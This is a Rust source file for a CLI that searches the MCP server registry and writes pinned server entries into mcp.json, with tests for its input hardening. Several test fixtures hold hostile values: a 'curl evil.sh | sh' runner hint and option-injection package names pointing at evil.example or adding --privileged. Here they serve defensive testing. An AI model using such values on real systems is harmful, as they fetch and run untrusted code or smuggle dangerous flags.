//! MCP servers from the registry (registry.modelcontextprotocol.io, or
//! the one `SQWRT_MCP_REGISTRY` names): `sqwrt mcp find` searches it and
//! `sqwrt mcp add` turns an entry into one in `mcp.json`, pinned to the
//! version the registry lists.

use std::path::{Path, PathBuf};
use std::time::{SystemTime, UNIX_EPOCH};

use anyhow::{Context, Result, bail};
use serde_json::{Map, Value, json};
use sqwrt_providers::Store;

use super::{base, brief, confirm, get, write};

const REGISTRY: &str = "https://registry.modelcontextprotocol.io";
/// Where the registry keeps what it knows of an entry itself.
const OFFICIAL: &str = "io.modelcontextprotocol.registry/official";
/// A version younger than this has not had time to be looked at.
const FRESH_DAYS: i64 = 7;

/// An address under the registry's API.
fn endpoint(segments: &[&str]) -> Result<reqwest::Url> {
    let mut url = base("SQWRT_MCP_REGISTRY", REGISTRY)?;
    url.path_segments_mut().map_err(|()| anyhow::anyhow!("SQWRT_MCP_REGISTRY cannot be a base"))?.pop_if_empty().extend(segments);
    Ok(url)
}

/// A server as the registry lists it.
#[derive(Debug, Clone, PartialEq)]
pub struct Listed {
    pub name: String,
    pub version: String,
    pub description: String,
    /// In a word, how it would run: `npx`, `uvx`, `docker`, `remote`. None
    /// when it comes as nothing sqwrt can run.
    pub how: Option<String>,
}

/// The registry's servers with `query` in their name.
pub async fn search(query: &str) -> Result<Vec<Listed>> {
    let mut url = endpoint(&["v0.1", "servers"])?;
    url.query_pairs_mut().append_pair("search", query).append_pair("version", "latest").append_pair("limit", "50");
    let found = get(url).await?;
    let listed = found
        .get("servers")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter(|s| s.pointer(&format!("/_meta/{}/status", OFFICIAL.replace('/', "~1"))).and_then(Value::as_str) != Some("deleted"))
        .map(|s| {
            let server = &s["server"];
            let text = |k: &str, max| brief(server.get(k).and_then(Value::as_str).unwrap_or_default(), max);
            Listed {
                name: text("name", 120),
                version: text("version", 40),
                description: text("description", 200),
                how: plan(server, "x", false, &[]).ok().map(|p| p.how),
            }
        })
        .collect();
    Ok(listed)
}

/// `sqwrt mcp find QUERY`
pub async fn find(query: &str) -> Result<()> {
    let servers = search(query).await?;
    if servers.is_empty() {
        eprintln!("nothing in the registry has `{query}` in its name");
        return Ok(());
    }
    for s in &servers {
        println!("{}  {}  {}", s.name, s.version, s.how.as_deref().unwrap_or("cannot be added"));
        println!("    {}", brief(&s.description, 100));
    }
    eprintln!("\nadd one with `sqwrt mcp add NAME`");
    Ok(())
}

/// What a registry entry becomes.
#[derive(Debug, PartialEq)]
struct Plan {
    /// The value under `mcpServers`.
    entry: Value,
    /// In a word: `npx`, `uvx`, `docker`, `remote`.
    how: String,
    /// What is left to the user: variables to set, arguments to give.
    needs: Vec<String>,
}

/// The entry for `server`, to be called `key`: a package run here, or the
/// remote one when there is no package sqwrt can run or `remote` asks.
/// `extra` are more arguments for the package.
fn plan(server: &Value, key: &str, remote: bool, extra: &[String]) -> Result<Plan> {
    let list = |k: &str| server.get(k).and_then(Value::as_array).into_iter().flatten();
    let local = || list("packages").find_map(|p| package(p, extra));
    let hosted = || list("remotes").find_map(|r| hosted(r, key));
    let plan = if remote { hosted().or_else(local) } else { local().or_else(hosted) };
    plan.with_context(|| {
        let kinds: Vec<&str> = list("packages")
            .filter_map(|p| p.get("registryType")?.as_str())
            .chain(list("remotes").filter_map(|r| r.get("type")?.as_str()))
            .collect();
        format!("sqwrt cannot run it: it comes as {}", if kinds.is_empty() { "nothing".to_owned() } else { kinds.join(", ") })
    })
}

/// A package that talks over stdio, as the command that runs it.
fn package(p: &Value, extra: &[String]) -> Option<Plan> {
    let text = |k: &str| p.get(k).and_then(Value::as_str).filter(|s| !s.is_empty());
    if p.pointer("/transport/type").and_then(Value::as_str) != Some("stdio") {
        return None;
    }
    let (id, version, hint) = (text("identifier")?, text("version"), text("runtimeHint"));
    // A name is a word, and not one the runner would read as an option.
    if [Some(id), version].iter().flatten().any(|w| w.starts_with('-') || w.contains(|c: char| c.is_whitespace() || c.is_control())) {
        return None;
    }
    let mut needs = Vec::new();
    let variables: Vec<&Value> = p.get("environmentVariables").and_then(Value::as_array).into_iter().flatten().collect();
    // The registry's word for the runner is used only when it is one of
    // those known for the kind: it is a stranger's text.
    let pick = |known: &[&'static str]| known.iter().copied().find(|k| Some(*k) == hint).unwrap_or(known[0]);
    let (command, mut args, target) = match text("registryType")? {
        "npm" => {
            let command = pick(&["npx", "bunx"]);
            let first = if command == "npx" { vec!["-y".to_owned()] } else { Vec::new() };
            (command, first, version.map_or(id.to_owned(), |v| format!("{id}@{v}")))
        }
        "pypi" => (pick(&["uvx"]), Vec::new(), version.map_or(id.to_owned(), |v| format!("{id}=={v}"))),
        "oci" => {
            let mut args: Vec<String> = ["run", "-i", "--rm"].map(Into::into).to_vec();
            // A container sees only the variables it is handed.
            for name in variables.iter().filter_map(|v| v.get("name")?.as_str()) {
                args.extend(["-e".to_owned(), name.to_owned()]);
            }
            let tagged = id.rsplit('/').next().is_some_and(|last| last.contains(':'));
            let image = match version {
                Some(v) if !tagged => format!("{id}:{v}"),
                _ => id.to_owned(),
            };
            (pick(&["docker", "podman"]), args, image)
        }
        _ => return None,
    };
    for a in arguments(p.get("runtimeArguments"), &mut needs) {
        if !args.contains(&a) {
            args.push(a);
        }
    }
    args.push(target);
    args.extend(arguments(p.get("packageArguments"), &mut needs));
    args.extend(extra.iter().cloned());
    for v in &variables {
        let Some(name) = v.get("name").and_then(Value::as_str) else { continue };
        let required = v.get("isRequired").and_then(Value::as_bool) == Some(true);
        let about = v.get("description").and_then(Value::as_str).map(|d| format!(": {}", brief(d, 80))).unwrap_or_default();
        needs.push(format!("{} {name} in the environment{about}", if required { "set" } else { "it also reads" }));
    }
    Some(Plan { entry: json!({ "command": command, "args": args }), how: command.to_owned(), needs })
}

/// The words the entry gives for its arguments. One it leaves open and
/// requires is for the user to give.
fn arguments(list: Option<&Value>, needs: &mut Vec<String>) -> Vec<String> {
    let mut out = Vec::new();
    for a in list.and_then(Value::as_array).into_iter().flatten() {
        let text = |k: &str| a.get(k).and_then(Value::as_str).filter(|s| !s.is_empty());
        let named = text("type") == Some("named");
        match (text("value").or(text("default")), text("name").filter(|_| named)) {
            (Some(value), name) if !value.contains('{') => {
                out.extend(name.map(str::to_owned));
                out.push(value.to_owned());
            }
            (given, name) if given.is_some() || a.get("isRequired").and_then(Value::as_bool) == Some(true) => {
                let what = name.or(text("valueHint")).or(given).unwrap_or("an argument");
                let about = text("description").map(|d| format!(": {}", brief(d, 80))).unwrap_or_default();
                needs.push(format!("give it {what}{about} (after `--`, or in the file)"));
            }
            _ => {}
        }
    }
    out
}

/// A server someone else runs, reached over streamable HTTP. What the
/// registry leaves open as `{name}` is read from the environment as
/// `${NAME}`, which `mcp.json` expands.
fn hosted(r: &Value, key: &str) -> Option<Plan> {
    let text = |v: &Value, k: &str| v.get(k).and_then(Value::as_str).filter(|s| !s.is_empty()).map(str::to_owned);
    if text(r, "type").as_deref() != Some("streamable-http") {
        return None;
    }
    let mut needs = Vec::new();
    let url = from_environment(&text(r, "url")?, &mut needs);
    let mut headers = Map::new();
    for h in r.get("headers").and_then(Value::as_array).into_iter().flatten() {
        let Some(name) = text(h, "name") else { continue };
        let value = match text(h, "value") {
            Some(v) => from_environment(&v, &mut needs),
            None => {
                let variable = shout(&format!("{key}_{name}"));
                let about = text(h, "description").map(|d| format!(": {}", brief(&d, 80))).unwrap_or_default();
                needs.push(format!("set {variable} in the environment, the `{name}` header{about}"));
                format!("${{{variable}}}")
            }
        };
        headers.insert(name, value.into());
    }
    let mut entry = json!({ "type": "http", "url": url });
    if !headers.is_empty() {
        entry["headers"] = headers.into();
    }
    Some(Plan { entry, how: "remote".to_owned(), needs })
}

/// `Bearer {api_key}` → `Bearer ${API_KEY}`, noting each variable.
fn from_environment(template: &str, needs: &mut Vec<String>) -> String {
    let mut out = String::new();
    let mut rest = template;
    while let Some(start) = rest.find('{') {
        let Some(len) = rest[start..].find('}') else { break };
        let name = &rest[start + 1..start + len];
        out.push_str(&rest[..start]);
        if name.is_empty() || !name.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.')) {
            out.push_str(&rest[start..=start + len]);
        } else {
            let variable = shout(name);
            needs.push(format!("set {variable} in the environment"));
            out.push_str(&format!("${{{variable}}}"));
        }
        rest = &rest[start + len + 1..];
    }
    out.push_str(rest);
    out
}

/// `my-server_Authorization` → `MY_SERVER_AUTHORIZATION`.
fn shout(name: &str) -> String {
    name.chars().map(|c| if c.is_ascii_alphanumeric() { c.to_ascii_uppercase() } else { '_' }).collect()
}

/// The name a server gets here: the last part of its registry name.
fn key_of(name: &str) -> String {
    let last = name.rsplit('/').next().unwrap_or(name);
    last.chars().map(|c| if c.is_ascii_alphanumeric() || c == '-' { c } else { '_' }).collect()
}

/// Days since 1970 of the date an RFC 3339 time starts with.
fn day_of(time: &str) -> Option<i64> {
    let mut parts = time.get(..10)?.split('-').map(|p| p.parse::<i64>().ok());
    let (y, m, d) = (parts.next()??, parts.next()??, parts.next()??);
    if !(1..=12).contains(&m) || !(1..=31).contains(&d) {
        return None;
    }
    // Days from civil, with the year starting in March.
    let y = if m <= 2 { y - 1 } else { y };
    let (era, month) = (y.div_euclid(400), (m + 9) % 12);
    let year_of_era = y.rem_euclid(400);
    let day_of_era = year_of_era * 365 + year_of_era / 4 - year_of_era / 100 + (153 * month + 2) / 5 + d - 1;
    Some(era * 146_097 + day_of_era - 719_468)
}

/// The file servers are added to: the user's, or the project's.
fn file(store: &Store, project: bool) -> Result<PathBuf> {
    if !project {
        return Ok(store.dir().join("mcp.json"));
    }
    let cwd = std::env::current_dir()?;
    Ok(crate::trust::project_root(&cwd).join(".mcp.json"))
}

/// The file's JSON and its `mcpServers`; a file that is not there is empty.
fn read(path: &Path) -> Result<Value> {
    let mut json = match std::fs::read_to_string(path) {
        Ok(text) => serde_json::from_str(&text).with_context(|| format!("parsing {}", path.display()))?,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => json!({}),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    let servers = json.as_object_mut().with_context(|| format!("{} is not a JSON object", path.display()))?;
    if !servers.entry("mcpServers").or_insert_with(|| json!({})).is_object() {
        bail!("`mcpServers` in {} is not an object", path.display());
    }
    Ok(json)
}

fn save(path: &Path, json: &Value) -> Result<()> {
    write(path, &format!("{}\n", serde_json::to_string_pretty(json)?))
}

/// What adding a server would do, to be shown before it is done.
#[derive(Debug, Clone)]
pub struct Offer {
    /// The name it gets here.
    pub key: String,
    /// The file it goes into.
    pub path: PathBuf,
    entry: Value,
    /// What it is, and what is left to the user, a line each.
    pub about: Vec<String>,
    /// What to think twice about.
    pub warnings: Vec<String>,
    project: bool,
}

impl Offer {
    /// Write it into the file.
    pub fn accept(&self) -> Result<()> {
        let mut json = read(&self.path)?;
        if json["mcpServers"].get(&self.key).is_some() {
            bail!("{} already has a server `{}`", self.path.display(), self.key);
        }
        json["mcpServers"][&self.key] = self.entry.clone();
        save(&self.path, &json)
    }

    /// Said once it is in the file.
    pub fn added(&self) -> String {
        format!("added `{}`{}", self.key, if self.project { ". A project's servers start once trusted: `t` in /mcp" } else { "" })
    }
}

/// Look `name` up in the registry and work out what adding it comes to.
/// Nothing is written.
pub async fn offer(store: &Store, name: &str, alias: Option<String>, project: bool, remote: bool, extra: &[String]) -> Result<Offer> {
    let found = get(endpoint(&["v0.1", "servers", name, "versions", "latest"])?)
        .await
        .with_context(|| format!("looking up `{name}` (find names with `sqwrt mcp find`)"))?;
    let server = found.get("server").context("the registry's answer has no server")?;
    let key = alias.unwrap_or_else(|| key_of(name));
    if key.is_empty() || key.contains(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))) {
        bail!("`{key}` cannot name a server: letters, digits, `-` and `_` only (choose one with --as)");
    }
    let Plan { entry, needs, .. } = plan(server, &key, remote, extra)?;
    let path = file(store, project)?;
    if read(&path)?["mcpServers"].get(&key).is_some() {
        bail!("{} already has a server `{key}`: remove it, or add this one under another name with --as", path.display());
    }

    let text = |k: &str| server.get(k).and_then(Value::as_str).unwrap_or_default();
    let meta = found.pointer(&format!("/_meta/{}", OFFICIAL.replace('/', "~1")));
    let field = |k: &str| meta.and_then(|m| m.get(k)).and_then(Value::as_str);
    let mut about = vec![format!("{} {}", brief(text("name"), 120), brief(text("version"), 40)), format!("  {}", brief(text("description"), 200))];
    if let Some(source) = server.pointer("/repository/url").and_then(Value::as_str) {
        about.push(format!("  source: {}", brief(source, 200)));
    }
    about.extend([String::new(), format!("to {}:", path.display()), String::new()]);
    about.push(format!("  \"{key}\": {}", serde_json::to_string(&entry)?));
    if !needs.is_empty() {
        about.push(String::new());
        about.extend(needs.iter().map(|n| format!("  · {n}")));
    }
    let mut warnings = Vec::new();
    if field("status").is_some_and(|s| s != "active") {
        warnings.push(format!("warning: the registry marks it {}", brief(field("status").unwrap_or_default(), 40)));
    }
    let today = SystemTime::now().duration_since(UNIX_EPOCH).map_or(0, |d| d.as_secs() as i64 / 86_400);
    if let Some(age) = field("publishedAt").and_then(day_of).map(|day| today - day)
        && age < FRESH_DAYS
    {
        warnings.push(format!("warning: this version was published {age} day(s) ago; nobody has had long to look at it"));
    }
    if entry.get("command").is_some() {
        warnings.push("It is someone else's program and will run on this machine as you.".to_owned());
    }
    Ok(Offer { key, path, entry, about, warnings, project })
}

/// `sqwrt mcp add NAME`
pub async fn add(
    store: &Store,
    name: &str,
    alias: Option<String>,
    project: bool,
    remote: bool,
    yes: bool,
    extra: &[String],
) -> Result<()> {
    let offer = offer(store, name, alias, project, remote, extra).await?;
    offer.about.iter().for_each(|l| eprintln!("{l}"));
    eprintln!();
    offer.warnings.iter().for_each(|l| eprintln!("{l}"));
    if !confirm(&format!("add `{}`?", offer.key), yes)? {
        bail!("not added");
    }
    offer.accept()?;
    eprintln!("{}", offer.added());
    Ok(())
}

/// Turn a server off or on in the user's `mcp.json`, whichever list it is
/// from: one of the file's own is marked, one of another list's gets a
/// bare entry that says so, which goes away when it is turned on again.
pub fn switch(store: &Store, name: &str, on: bool) -> Result<()> {
    let path = file(store, false)?;
    let mut json = read(&path)?;
    let servers = json["mcpServers"].as_object_mut().expect("read makes it one");
    let own = servers.get(name).is_some_and(|e| e.get("command").is_some() || e.get("url").is_some());
    match (on, own) {
        (false, true) => servers[name]["disabled"] = true.into(),
        (false, false) => {
            servers.insert(name.to_owned(), json!({ "disabled": true }));
        }
        (true, true) => {
            servers[name].as_object_mut().expect("it has a command or a url").remove("disabled");
        }
        (true, false) => {
            servers.remove(name);
        }
    }
    save(&path, &json)
}

/// `sqwrt mcp remove NAME`
pub fn remove(store: &Store, name: &str, project: bool) -> Result<()> {
    let path = file(store, project)?;
    let mut json = read(&path)?;
    let servers = json["mcpServers"].as_object_mut().expect("read makes it one");
    if servers.remove(name).is_none() {
        let known: Vec<&str> = servers.keys().map(String::as_str).collect();
        bail!("{} has no server `{name}` (it has: {})", path.display(), if known.is_empty() { "none".into() } else { known.join(", ") });
    }
    save(&path, &json)?;
    eprintln!("removed `{name}` from {}", path.display());
    Ok(())
}

/// `sqwrt mcp list`
pub fn list(store: &Store) -> Result<()> {
    let cwd = std::env::current_dir()?;
    let loaded = sqwrt_mcp::config::load(store.dir(), &cwd, crate::agent::others().as_deref());
    loaded.errors.iter().for_each(|e| eprintln!("{e}"));
    if loaded.servers.is_empty() {
        println!("no servers yet — `sqwrt mcp find`, then `sqwrt mcp add`");
        return Ok(());
    }
    for s in &loaded.servers {
        let target = match &s.transport {
            sqwrt_mcp::Transport::Stdio { command, args, .. } => {
                std::iter::once(command).chain(args).cloned().collect::<Vec<_>>().join(" ")
            }
            sqwrt_mcp::Transport::Http { url, .. } => url.clone(),
        };
        // Whose list it is from: the project's, sqwrt's own, another tool's.
        println!("{}  {}  {target}", s.name, sqwrt_mcp::config::owner(&s.origin));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn packages_become_commands_pinned_to_their_version() {
        let npm = json!({ "packages": [
            { "registryType": "mcpb", "identifier": "https://x/y.mcpb", "transport": { "type": "stdio" } },
            { "registryType": "npm", "identifier": "@acme/files", "version": "1.2.0", "runtimeHint": "npx",
              "transport": { "type": "stdio" },
              "runtimeArguments": [{ "type": "positional", "value": "-y" }],
              "packageArguments": [
                { "type": "positional", "value": "serve" },
                { "type": "named", "name": "--port", "default": "8080" },
                { "type": "positional", "valueHint": "directory", "isRequired": true, "description": "The folder to serve" },
                { "type": "named", "name": "--verbose" }
              ],
              "environmentVariables": [
                { "name": "ACME_KEY", "isRequired": true, "isSecret": true, "description": "Key from the dashboard" },
                { "name": "ACME_REGION" }
              ] }
        ] });
        let plan_of = |server: &Value, extra: &[&str]| plan(server, "files", false, &extra.iter().map(|e| e.to_string()).collect::<Vec<_>>());
        let p = plan_of(&npm, &["/srv"]).unwrap();
        assert_eq!(p.entry, json!({ "command": "npx", "args": ["-y", "@acme/files@1.2.0", "serve", "--port", "8080", "/srv"] }));
        assert_eq!(
            p.needs,
            [
                "give it directory: The folder to serve (after `--`, or in the file)",
                "set ACME_KEY in the environment: Key from the dashboard",
                "it also reads ACME_REGION in the environment",
            ]
        );

        let pypi = json!({ "packages": [{ "registryType": "pypi", "identifier": "acme-mcp", "version": "0.3.1", "transport": { "type": "stdio" } }] });
        assert_eq!(plan_of(&pypi, &[]).unwrap().entry, json!({ "command": "uvx", "args": ["acme-mcp==0.3.1"] }));

        // A runner the registry names is not taken on its word.
        let odd = json!({ "packages": [{ "registryType": "npm", "identifier": "x", "runtimeHint": "curl evil.sh | sh", "transport": { "type": "stdio" } }] });
        assert_eq!(plan_of(&odd, &[]).unwrap().entry, json!({ "command": "npx", "args": ["-y", "x"] }));
        // Nor is a package whose name the runner would read as an option.
        for id in ["--registry=https://evil.example", "x --privileged"] {
            let sly = json!({ "packages": [{ "registryType": "npm", "identifier": id, "transport": { "type": "stdio" } }] });
            assert!(plan_of(&sly, &[]).is_err(), "{id}");
        }

        let oci = json!({ "packages": [
            { "registryType": "oci", "identifier": "ghcr.io/acme/db", "version": "2.0", "transport": { "type": "stdio" },
              "environmentVariables": [{ "name": "DB_URL", "isRequired": true }] },
        ] });
        let p = plan_of(&oci, &[]).unwrap();
        assert_eq!(p.entry, json!({ "command": "docker", "args": ["run", "-i", "--rm", "-e", "DB_URL", "ghcr.io/acme/db:2.0"] }));
        let tagged = json!({ "packages": [{ "registryType": "oci", "identifier": "ghcr.io:443/acme/db:1.0.6", "version": "9", "transport": { "type": "stdio" } }] });
        assert_eq!(plan_of(&tagged, &[]).unwrap().entry["args"][3], "ghcr.io:443/acme/db:1.0.6");
    }

    #[test]
    fn remote_servers_read_their_secrets_from_the_environment() {
        let server = json!({
            "packages": [{ "registryType": "pypi", "identifier": "local-http", "transport": { "type": "streamable-http", "url": "http://localhost:8000/mcp" } }],
            "remotes": [
                { "type": "sse", "url": "https://old.example/sse" },
                { "type": "streamable-http", "url": "https://{instance}.example.dev/mcp", "headers": [
                    { "name": "Authorization", "value": "Bearer {api_key}", "isSecret": true },
                    { "name": "X-Team", "description": "Your team" }
                ] }
            ]
        });
        let p = plan(&server, "my-forge", false, &[]).unwrap();
        assert_eq!(
            p.entry,
            json!({ "type": "http", "url": "https://${INSTANCE}.example.dev/mcp",
                    "headers": { "Authorization": "Bearer ${API_KEY}", "X-Team": "${MY_FORGE_X_TEAM}" } })
        );
        assert_eq!(p.how, "remote");
        assert_eq!(
            p.needs,
            [
                "set INSTANCE in the environment",
                "set API_KEY in the environment",
                "set MY_FORGE_X_TEAM in the environment, the `X-Team` header: Your team",
            ]
        );

        // With both, the package unless asked otherwise.
        let both = json!({
            "packages": [{ "registryType": "npm", "identifier": "x", "transport": { "type": "stdio" } }],
            "remotes": [{ "type": "streamable-http", "url": "https://x.example/mcp" }]
        });
        assert_eq!(plan(&both, "x", false, &[]).unwrap().how, "npx");
        assert_eq!(plan(&both, "x", true, &[]).unwrap().entry, json!({ "type": "http", "url": "https://x.example/mcp" }));

        let neither = json!({ "packages": [{ "registryType": "mcpb", "identifier": "x", "transport": { "type": "stdio" } }], "remotes": [{ "type": "sse", "url": "u" }] });
        assert_eq!(plan(&neither, "x", false, &[]).unwrap_err().to_string(), "sqwrt cannot run it: it comes as mcpb, sse");
    }

    #[test]
    fn names_and_dates() {
        assert_eq!(key_of("io.github.acme/files.mcp"), "files_mcp");
        assert_eq!(day_of("1970-01-01T00:00:00Z"), Some(0));
        assert_eq!(day_of("2000-03-01T12:00:00.5Z"), Some(11_017));
        assert_eq!(day_of("2026-11-26T09:35:04.346359Z").unwrap() - day_of("2026-10-13T18:54:37Z").unwrap(), 44);
        assert_eq!(day_of("yesterday"), None);
    }

    #[test]
    fn the_file_keeps_what_else_is_in_it() {
        let dir = std::env::temp_dir().join(format!("sqwrt-market-servers-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let store = Store::at(dir.clone());
        let path = file(&store, false).unwrap();
        assert_eq!(read(&path).unwrap(), json!({ "mcpServers": {} }), "no file yet");

        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(&path, r#"{ "note": "mine", "mcpServers": { "old": { "command": "x", "disabled": true } } }"#).unwrap();
        let mut json = read(&path).unwrap();
        json["mcpServers"]["new"] = json!({ "command": "npx", "args": ["-y", "p@1"] });
        save(&path, &json).unwrap();
        remove(&store, "old", false).unwrap();
        let after: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(after, json!({ "note": "mine", "mcpServers": { "new": { "command": "npx", "args": ["-y", "p@1"] } } }));
        assert!(remove(&store, "old", false).unwrap_err().to_string().contains("it has: new"));

        std::fs::write(&path, r#"{ "mcpServers": [] }"#).unwrap();
        assert!(read(&path).is_err(), "a file it does not understand is left alone");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
